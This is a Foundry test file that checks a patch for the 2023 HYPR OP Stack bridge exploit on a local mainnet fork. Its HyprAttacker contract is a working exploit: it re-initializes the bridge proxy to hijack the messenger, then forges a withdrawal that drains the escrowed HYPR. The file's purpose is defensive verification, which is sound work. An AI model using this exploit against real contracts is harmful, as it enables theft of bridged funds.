// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Hypr OP Stack bridge exploit (Dec 2023).
//
// The fix (patch/fix.diff): L1StandardBridge.initialize() loses the `clearLegacySlot`
// modifier, which ran `sstore(0, 0)` before `reinitializer(2)` and so wiped the
// Initializable `_initialized` flag (slot 0) on every call. This is the change Optimism
// made in commit f4a234c (the version bump to 3 in that commit is left out, see patch.json).
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain implementation's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-12-HYPR_exp --match-path test/HYPR_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
}

interface IBridge {
    function initialize(address _messenger) external;
    function messenger() external view returns (address);
    function finalizeERC20Withdrawal(
        address _l1Token,
        address _l2Token,
        address _from,
        address _to,
        uint256 _amount,
        bytes calldata _extraData
    ) external;
}

address constant HYPR = 0x31aDdA225642a8f4D7e90d4152BE6661ab22a5a2;
address constant BRIDGE = 0x40C31236B228935b0329eFF066B1AD96e319595e; // L1ChugSplashProxy
address constant BRIDGE_IMPL = 0xE468B43b4Ae4D750Cd6a5D7EdACC1A751302c99C; // L1StandardBridge v1.2.1
address constant REAL_MESSENGER = 0xf0e9A593D3b252511adfB5eA16EBF0a0450b2A11; // slot 3 at the fork block
address constant L2_BRIDGE = 0x4200000000000000000000000000000000000010; // OTHER_BRIDGE
address constant L2_TOKEN = 0xD7a421A6786cF4951a8FaE10385680222D63f89a;

/// The DeFiHackLabs attack from test/HYPR_exp.sol, moved into its own contract so it can
/// run against both versions. It is its own fake messenger.
contract HyprAttacker {
    function run() external {
        IBridge(BRIDGE).initialize(address(this));
        IBridge(BRIDGE).finalizeERC20Withdrawal(HYPR, L2_TOKEN, BRIDGE, address(this), 2_570_000 * 1e18, bytes(""));
    }

    function xDomainMessageSender() external pure returns (address) {
        return L2_BRIDGE;
    }
}

/// Stand-in for the real L1CrossDomainMessenger (its code is not in the fork state): while
/// relaying a proven L2 -> L1 message it reports the L2 bridge as the sender, as the real one does.
contract RelayingMessenger {
    address private sender;

    function relay(address target, bytes calldata data, address l2Sender) external {
        sender = l2Sender;
        (bool ok, bytes memory ret) = target.call(data);
        sender = address(0);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
    }

    function xDomainMessageSender() external view returns (address) {
        return sender;
    }
}

contract HyprPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe468b43b4ae4d750cd6a5d7edacc1a751302c99c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_774_584);
        vm.label(HYPR, "HYPR");
        vm.label(BRIDGE, "L1StandardBridgeProxy");
        vm.label(BRIDGE_IMPL, "L1StandardBridgeImpl");
        vm.label(REAL_MESSENGER, "L1CrossDomainMessenger");
    }

    function _applyPatch() internal {
        vm.etch(BRIDGE_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _initializedVersion() internal view returns (uint256) {
        return uint256(vm.load(BRIDGE, bytes32(0))) & 0xff;
    }

    /// Control: the unpatched bridge is re-initialized and drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsBridge() public {
        uint256 bridgeBefore = IERC20Min(HYPR).balanceOf(BRIDGE);
        HyprAttacker attacker = new HyprAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: bridge HYPR before", bridgeBefore, 18);
        emit log_named_decimal_uint("vulnerable: bridge HYPR after", IERC20Min(HYPR).balanceOf(BRIDGE), 18);
        emit log_named_decimal_uint("vulnerable: attacker HYPR", IERC20Min(HYPR).balanceOf(address(attacker)), 18);
        assertEq(IBridge(BRIDGE).messenger(), address(attacker), "messenger hijacked");
        assertEq(IERC20Min(HYPR).balanceOf(address(attacker)), 2_570_000 ether, "attacker drained the escrow");
    }

    /// The patched bridge: the same attack reverts at initialize() and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 bridgeBefore = IERC20Min(HYPR).balanceOf(BRIDGE);
        assertEq(_initializedVersion(), 2, "proxy was initialized at deployment");

        HyprAttacker attacker = new HyprAttacker();
        vm.expectRevert("Initializable: contract is already initialized");
        attacker.run();

        emit log_named_decimal_uint("patched: bridge HYPR before", bridgeBefore, 18);
        emit log_named_decimal_uint("patched: bridge HYPR after", IERC20Min(HYPR).balanceOf(BRIDGE), 18);
        emit log_named_address("patched: messenger", IBridge(BRIDGE).messenger());
        assertEq(IBridge(BRIDGE).messenger(), REAL_MESSENGER, "messenger unchanged");
        assertEq(IERC20Min(HYPR).balanceOf(BRIDGE), bridgeBefore, "escrow intact");
        assertEq(IERC20Min(HYPR).balanceOf(address(attacker)), 0, "attacker got nothing");
        assertEq(_initializedVersion(), 2, "version flag intact");

        // Without the hijack, the forged finalization alone is rejected by onlyOtherBridge.
        vm.expectRevert("StandardBridge: function can only be called from the other bridge");
        IBridge(BRIDGE).finalizeERC20Withdrawal(HYPR, L2_TOKEN, BRIDGE, address(this), 1 ether, bytes(""));
    }

    /// A fresh (never initialized) proxy can still be initialized once, and only once.
    function test_patched_initializeRunsOnceOnFreshProxy() public {
        _applyPatch();
        vm.store(BRIDGE, bytes32(0), bytes32(0)); // model a newly deployed proxy
        vm.store(BRIDGE, bytes32(uint256(3)), bytes32(0));

        IBridge(BRIDGE).initialize(REAL_MESSENGER);
        assertEq(IBridge(BRIDGE).messenger(), REAL_MESSENGER, "first initialize sets the messenger");
        assertEq(_initializedVersion(), 2, "version 2 recorded");

        vm.expectRevert("Initializable: contract is already initialized");
        IBridge(BRIDGE).initialize(address(0xBEEF));
        assertEq(IBridge(BRIDGE).messenger(), REAL_MESSENGER, "second initialize cannot re-point it");
    }

    /// A genuine L2 -> L1 withdrawal relayed by the messenger still pays out from the escrow.
    function test_patched_relayedWithdrawalStillPays() public {
        _applyPatch();
        vm.etch(REAL_MESSENGER, address(new RelayingMessenger()).code);
        address user = makeAddr("user");
        uint256 bridgeBefore = IERC20Min(HYPR).balanceOf(BRIDGE);

        bytes memory call_ = abi.encodeCall(
            IBridge.finalizeERC20Withdrawal, (HYPR, L2_TOKEN, user, user, 1_000 ether, bytes(""))
        );
        RelayingMessenger(REAL_MESSENGER).relay(BRIDGE, call_, L2_BRIDGE);

        assertEq(IERC20Min(HYPR).balanceOf(user), 1_000 ether, "user receives the withdrawal");
        assertEq(IERC20Min(HYPR).balanceOf(BRIDGE), bridgeBefore - 1_000 ether, "escrow pays it");

        // A message from any other L2 sender is still rejected.
        vm.expectRevert("StandardBridge: function can only be called from the other bridge");
        RelayingMessenger(REAL_MESSENGER).relay(BRIDGE, call_, address(0xBAD));
    }
}
